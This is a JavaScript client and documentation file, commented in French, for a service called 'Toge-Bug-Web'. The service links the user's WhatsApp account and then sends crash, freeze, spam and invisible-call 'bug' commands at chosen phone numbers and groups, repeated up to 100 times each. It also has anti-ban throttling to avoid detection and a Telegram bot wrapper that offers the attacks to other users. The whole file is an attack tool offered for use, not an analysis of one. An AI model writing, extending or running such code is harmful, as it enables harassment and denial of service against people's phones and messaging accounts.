// example.js - Documentation complète de l'API Toge-Bug-Web
// API URL: https://api.web.togehost.online

const axios = require('axios');

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// CONFIGURATION
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
const API_URL = 'https://api.web.togehost.online';

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// 1. GÉNÉRER UN TOKEN API
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Endpoint: POST /v1/token/generate
// Description: Crée un token API gratuit pour utiliser l'API
// 
// Body:
//   {
//     "label": "Mon Bot WhatsApp",    // (optionnel) Label du token
//     "owner_name": "Jean"            // (optionnel) Nom du propriétaire
//   }
//
// Réponse (201):
//   {
//     "success": true,
//     "token": "tok_abc123def456...",      // Votre token à garder secret
//     "daily_limit": 50,                    // Limite de commandes par jour
//     "expires_at": null,                   // Date d'expiration ou null
//     "message": "✅ Token créé...",
//     "usage": {
//       "connect": "POST /v1/connect  | Header: x-api-token: <token>",
//       "command": "POST /v1/command  | Header: x-api-token: <token>",
//       "status": "GET  /v1/status   | Header: x-api-token: <token>"
//     }
//   }

async function generateToken() {
    console.log('🔑 Génération d\'un token...');
    
    const response = await axios.post(`${API_URL}/v1/token/generate`, {
        label: 'Mon Bot WhatsApp',
        owner_name: 'Jean Dupont'
    });
    
    console.log('✅ Token créé:', response.data);
    return response.data.token;
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// 2. CONNECTER WHATSAPP (PAIRING)
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Endpoint: POST /v1/connect
// Description: Connecte un numéro WhatsApp et retourne le code de pairing
// Header requis: x-api-token: <votre_token>
//
// Body:
//   {
//     "number": "33612345678"        // Numéro au format international
//   }
//
// Réponse (200):
//   {
//     "success": true,
//     "pairingCode": "ABCD-EFGH",        // Code à entrer dans WhatsApp
//     "expiresIn": 60,                   // Le code expire dans 60 secondes
//     "instructions": [
//       "1. Ouvrez WhatsApp sur votre téléphone",
//       "2. Allez dans Paramètres → Appareils liés",
//       "3. Appuyez sur « Lier un appareil »",
//       "4. Choisissez « Lier avec un numéro »",
//       "5. Entrez le code ci-dessus"
//     ]
//   }
//
// Ou si déjà connecté:
//   {
//     "success": true,
//     "status": "already_connected",
//     "message": "Numéro 33612345678 déjà connecté."
//   }

async function connectWhatsApp(token, number) {
    console.log('📱 Connexion WhatsApp pour', number);
    
    const response = await axios.post(`${API_URL}/v1/connect`, 
        { number: number },
        { headers: { 'x-api-token': token } }
    );
    
    if (response.data.pairingCode) {
        console.log('✅ Code de pairing:', response.data.pairingCode);
        console.log('📋 Instructions:', response.data.instructions.join('\n'));
    }
    
    return response.data;
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// 3. VÉRIFIER LE STATUT DU PAIRING
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Endpoint: GET /v1/pairing-status?number=<numero>
// Description: Vérifie si le pairing a réussi
// Header requis: x-api-token: <votre_token>
//
// Réponse (200):
//   {
//     "success": true,
//     "status": "connected",      // connected | pairing | disconnected | not_found
//     "jid": "33612345678@s.whatsapp.net",
//     "connectedAt": "2026-01-15T10:30:00.000Z"
//   }

async function checkPairingStatus(token, number) {
    console.log('🔍 Vérification du statut pour', number);
    
    const response = await axios.get(`${API_URL}/v1/pairing-status?number=${number}`, {
        headers: { 'x-api-token': token }
    });
    
    console.log('📊 Statut:', response.data.status);
    return response.data;
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// 4. EXÉCUTER UNE COMMANDE
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Endpoint: POST /v1/command
// Description: Exécute une commande sur WhatsApp
// Header requis: x-api-token: <votre_token>
//
// Body pour commandes individuelles (xandroid, iosinvisible, etc.):
//   {
//     "type": "xandroid",
//     "number": "33612345678",
//     "repeat": 30                  // Optionnel, défaut: 30, max: 100
//   }
//
// Body pour commandes de groupe (xgc, gcfrz):
//   {
//     "type": "xgc",
//     "groupJid": "120363123456789@g.us",
//     "repeat": 30
//   }
//
// Réponse (200):
//   {
//     "success": true,
//     "command": "xandroid",
//     "target": "33612345678",
//     "repeat": 30,
//     "message": "✅ xandroid lancé sur 33612345678",
//     "quota": {
//       "used_today": 5,
//       "limit": 50,
//       "remaining": 45
//     }
//   }
//
// Erreur (429 - Anti-ban):
//   {
//     "error": "⏳ Anti-Ban : 3 commandes exécutées en 1 heure...",
//     "code": "ANTI_BAN",
//     "unblockAt": "2026-01-15T11:30:00.000Z",
//     "retryAfterMinutes": 30
//   }

async function executeCommand(token, type, params) {
    console.log(`⚡ Exécution de la commande: ${type}`);
    
    const response = await axios.post(`${API_URL}/v1/command`,
        { type, ...params },
        { headers: { 'x-api-token': token } }
    );
    
    console.log('✅ Commande exécutée:', response.data);
    return response.data;
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// 5. VOIR LE STATUT DU TOKEN
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Endpoint: GET /v1/status
// Description: Affiche l'état du token et de la session WhatsApp
// Header requis: x-api-token: <votre_token>
//
// Réponse (200):
//   {
//     "success": true,
//     "token": {
//       "label": "Mon Bot WhatsApp",
//       "owner": "TOGE INUMAKI",
//       "active": true,
//       "created_at": "2026-01-15T10:00:00.000Z",
//       "expires_at": null
//     },
//     "usage": {
//       "today": 5,              // Commandes utilisées aujourd'hui
//       "limit": 50,            // Limite journalière
//       "remaining": 45,
//       "reset_at": "Minuit (UTC)"
//     },
//     "anti_ban": {
//       "blocked": false,      // true si le token est en anti-ban
//       "unblockAt": null,
//       "retryAfterMinutes": 0
//     },
//     "whatsapp": {
//       "connected": true,
//       "devices": [
//         {
//           "phoneNumber": "33612345678",
//           "status": "connected",
//           "jid": "33612345678@s.whatsapp.net",
//           "connectedAt": "2026-01-15T10:30:00.000Z"
//         }
//       ]
//     }
//   }

async function getStatus(token) {
    console.log('📊 Récupération du statut...');
    
    const response = await axios.get(`${API_URL}/v1/status`, {
        headers: { 'x-api-token': token }
    });
    
    console.log('📊 Statut:', response.data);
    return response.data;
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// 6. HISTORIQUE DES COMMANDES
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Endpoint: GET /v1/history?limit=20&offset=0
// Description: Historique des commandes exécutées
// Header requis: x-api-token: <votre_token>
//
// Réponse (200):
//   {
//     "success": true,
//     "total": 15,              // Nombre total de commandes
//     "logs": [
//       {
//         "command_type": "xandroid",
//         "target": "33612345678",
//         "status": "success",
//         "error_msg": null,
//         "used_at": "2024-01-15T10:35:00.000Z"
//       }
//     ]
//   }

async function getHistory(token, limit = 20) {
    console.log('📜 Récupération de l\'historique...');
    
    const response = await axios.get(`${API_URL}/v1/history?limit=${limit}`, {
        headers: { 'x-api-token': token }
    });
    
    console.log(`📜 ${response.data.logs.length} commandes trouvées`);
    return response.data;
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// 7. LISTER LES COMMANDES DISPONIBLES
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Endpoint: GET /v1/commands
// Description: Liste toutes les commandes disponibles
// Pas de token requis
//
// Réponse (200):
//   {
//     "success": true,
//     "commands": [
//       { "name": "xandroid", "params": ["number"], "description": "Bug Android" },
//       { "name": "iosinvisible", "params": ["number", "repeat"], "description": "Bug iOS" },
//       { "name": "oneshot", "params": ["number", "repeat"], "description": "OneShot" },
//       { "name": "spam", "params": ["number", "repeat"], "description": "Spam" },
//       { "name": "close", "params": ["number", "repeat"], "description": "Close" },
//       { "name": "forcedelay", "params": ["number", "repeat"], "description": "ForceDelay" },
//       { "name": "invcall", "params": ["number", "repeat"], "description": "Invisible Call" },
//       { "name": "xgc", "params": ["groupJid", "repeat"], "description": "XGC" },
//       { "name": "gcfrz", "params": ["groupJid", "repeat"], "description": "GcFrz" }
//     ],
//     "note": "repeat max: 100 (défaut: 30)"
//   }

async function listCommands() {
    console.log('📋 Liste des commandes...');
    
    const response = await axios.get(`${API_URL}/v1/commands`);
    
    console.log('📋 Commandes disponibles:');
    response.data.commands.forEach(cmd => {
        console.log(`  - ${cmd.name}: ${cmd.description}`);
    });
    
    return response.data;
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// 8. DÉCONNECTER WHATSAPP
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Endpoint: DELETE /v1/disconnect
// Description: Déconnecte un numéro WhatsApp
// Header requis: x-api-token: <votre_token>
//
// Body:
//   {
//     "number": "33612345678"
//   }
//
// Réponse (200):
//   {
//     "success": true,
//     "message": "Numéro 33612345678 déconnecté."
//   }

async function disconnect(token, number) {
    console.log('🔌 Déconnexion de', number);
    
    const response = await axios.delete(`${API_URL}/v1/disconnect`, {
        data: { number: number },
        headers: { 'x-api-token': token }
    });
    
    console.log('✅', response.data.message);
    return response.data;
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// 9. SANTÉ DE L'API (PUBLIC)
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Endpoint: GET /health
// Description: Vérifie si l'API est en ligne
// Pas de token requis
//
// Réponse (200):
//   {
//     "status": "ok",
//     "version": "1.0.0",
//     "timestamp": "2024-01-15T10:00:00.000Z",
//     "maintenance": false,
//     "activeSessions": 15
//   }

async function healthCheck() {
    console.log('🏥 Vérification de la santé de l\'API...');
    
    const response = await axios.get(`${API_URL}/health`);
    
    console.log('✅ API en ligne:', response.data);
    return response.data;
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// EXEMPLES D'UTILISATION
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

async function runExamples() {
    try {
        // 1. Vérifier que l'API est en ligne
        await healthCheck();
        
        // 2. Générer un token
        const token = await generateToken();
        console.log('🔑 Token:', token);
        
        // 3. Voir les commandes disponibles
        await listCommands();
        
        // 4. Connecter WhatsApp (remplacez par votre numéro)
        // await connectWhatsApp(token, '33612345678');
        
        // 5. Vérifier le statut du pairing
        // await checkPairingStatus(token, '33612345678');
        
        // 6. Exécuter une commande
        // await executeCommand(token, 'xandroid', { number: '33612345678' });
        // await executeCommand(token, 'spam', { number: '33612345678', repeat: 10 });
        // await executeCommand(token, 'xgc', { groupJid: '120363123456789@g.us' });
        
        // 7. Voir le statut
        await getStatus(token);
        
        // 8. Voir l'historique
        await getHistory(token, 10);
        
        // 9. Déconnecter
        // await disconnect(token, '33612345678');
        
    } catch (error) {
        console.error('❌ Erreur:', error.response?.data || error.message);
    }
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// EXEMPLE POUR UN BOT TELEGRAM
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

/*
// Utilisation avec un bot Telegram (telegraf)
const { Telegraf } = require('telegraf');
const bot = new Telegraf('VOTRE_TOKEN_TELEGRAM');

// Stockage des tokens par utilisateur Telegram
const userTokens = new Map();

// Commande /start
bot.command('start', async (ctx) => {
    await ctx.reply('🤖 Bot Toge-Bug-Web\n\n' +
        'Commandes disponibles:\n' +
        '/token - Créer un token API\n' +
        '/connect <numéro> - Connecter WhatsApp\n' +
        '/status - Voir le statut\n' +
        '/command <type> <numéro> - Exécuter une commande\n' +
        '/commands - Voir toutes les commandes\n' +
        '/disconnect - Déconnecter WhatsApp');
});

// Commande /token
bot.command('token', async (ctx) => {
    try {
        const result = await axios.post(`${API_URL}/v1/token/generate`, {
            label: `Telegram_${ctx.from.id}`,
            owner_name: ctx.from.username || ctx.from.first_name
        });
        userTokens.set(ctx.from.id, result.data.token);
        await ctx.reply(`✅ Token créé:\n\`${result.data.token}\`\n\nLimite: ${result.data.daily_limit} commandes/jour`, {
            parse_mode: 'Markdown'
        });
    } catch (error) {
        await ctx.reply('❌ Erreur: ' + error.message);
    }
});

// Commande /connect
bot.command('connect', async (ctx) => {
    const number = ctx.message.text.split(' ')[1];
    if (!number) {
        return ctx.reply('❌ Utilisation: /connect 33612345678');
    }
    
    const token = userTokens.get(ctx.from.id);
    if (!token) {
        return ctx.reply('❌ Créez d\'abord un token avec /token');
    }
    
    try {
        const response = await axios.post(`${API_URL}/v1/connect`,
            { number },
            { headers: { 'x-api-token': token } }
        );
        
        if (response.data.pairingCode) {
            await ctx.reply(`📱 Code de pairing: \`${response.data.pairingCode}\`\n\n` +
                response.data.instructions.join('\n'), {
                parse_mode: 'Markdown'
            });
        } else {
            await ctx.reply('✅ ' + response.data.message);
        }
    } catch (error) {
        await ctx.reply('❌ Erreur: ' + error.message);
    }
});

// Commande /command
bot.command('command', async (ctx) => {
    const args = ctx.message.text.split(' ');
    if (args.length < 3) {
        return ctx.reply('❌ Utilisation: /command xandroid 33612345678');
    }
    
    const type = args[1];
    const number = args[2];
    const repeat = parseInt(args[3]) || 30;
    
    const token = userTokens.get(ctx.from.id);
    if (!token) {
        return ctx.reply('❌ Créez d\'abord un token avec /token');
    }
    
    try {
        const response = await axios.post(`${API_URL}/v1/command`,
            { type, number, repeat },
            { headers: { 'x-api-token': token } }
        );
        
        await ctx.reply(`✅ Commande exécutée!\n` +
            `Type: ${response.data.command}\n` +
            `Cible: ${response.data.target}\n` +
            `Répétitions: ${response.data.repeat}\n` +
            `Quota restant: ${response.data.quota.remaining}/${response.data.quota.limit}`);
    } catch (error) {
        await ctx.reply('❌ Erreur: ' + (error.response?.data?.error || error.message));
    }
});

// Commande /status
bot.command('status', async (ctx) => {
    const token = userTokens.get(ctx.from.id);
    if (!token) {
        return ctx.reply('❌ Créez d\'abord un token avec /token');
    }
    
    try {
        const response = await axios.get(`${API_URL}/v1/status`, {
            headers: { 'x-api-token': token }
        });
        
        const status = response.data;
        let msg = `📊 STATUT\n\n`;
        msg += `🔑 Token: ${status.token.label || 'Sans label'}\n`;
        msg += `📅 Utilisation: ${status.usage.today}/${status.usage.limit}\n`;
        msg += `📱 WhatsApp: ${status.whatsapp.connected ? '✅ Connecté' : '❌ Non connecté'}\n`;
        
        if (status.whatsapp.devices.length > 0) {
            status.whatsapp.devices.forEach(d => {
                msg += `  📱 ${d.phoneNumber}: ${d.status}\n`;
            });
        }
        
        if (status.anti_ban.blocked) {
            msg += `\n⛔ Anti-Ban actif: ${status.anti_ban.retryAfterMinutes} minutes`;
        }
        
        await ctx.reply(msg);
    } catch (error) {
        await ctx.reply('❌ Erreur: ' + error.message);
    }
});

bot.launch();
*/

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// EXÉCUTION
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

// Lancer les exemples
runExamples();

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// RÉFÉRENCE RAPIDE DES COMMANDES
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

/*
┌─────────────────┬───────────────┬──────────────────────────────────────────┐
│ Commande        │ Paramètres    │ Description                              │
├─────────────────┼───────────────┼──────────────────────────────────────────┤
│ xandroid        │ number        │ Bug Android - Crash WhatsApp             │
│ iosinvisible    │ number,repeat │ Bug iOS - Messages invisibles            │
│ oneshot         │ number,repeat │ OneShot - Crash instantané               │
│ spam            │ number,repeat │ Spam de messages                         │
│ close           │ number,repeat │ Fermeture forcée WhatsApp                │
│ forcedelay      │ number,repeat │ Délai forcé sur la connexion             │
│ invcall         │ number,repeat │ Appel invisible                          │
│ xgc             │ groupJid,repeat│ Bug de groupe WhatsApp                   │
│ gcfrz           │ groupJid,repeat│ Gel de groupe WhatsApp                   │
└─────────────────┴───────────────┴──────────────────────────────────────────┘

📌 Règles importantes:
  - repeat max: 100 (défaut: 30)
  - Nombre: format international sans + (ex: 33612345678)
  - GroupJid: ex: 120363123456789@g.us
  - Anti-ban: 3 commandes par heure maximum
  - Limite journalière: 50 commandes par défaut
*/

module.exports = {
    generateToken,
    connectWhatsApp,
    checkPairingStatus,
    executeCommand,
    getStatus,
    getHistory,
    listCommands,
    disconnect,
    healthCheck,
    API_URL
};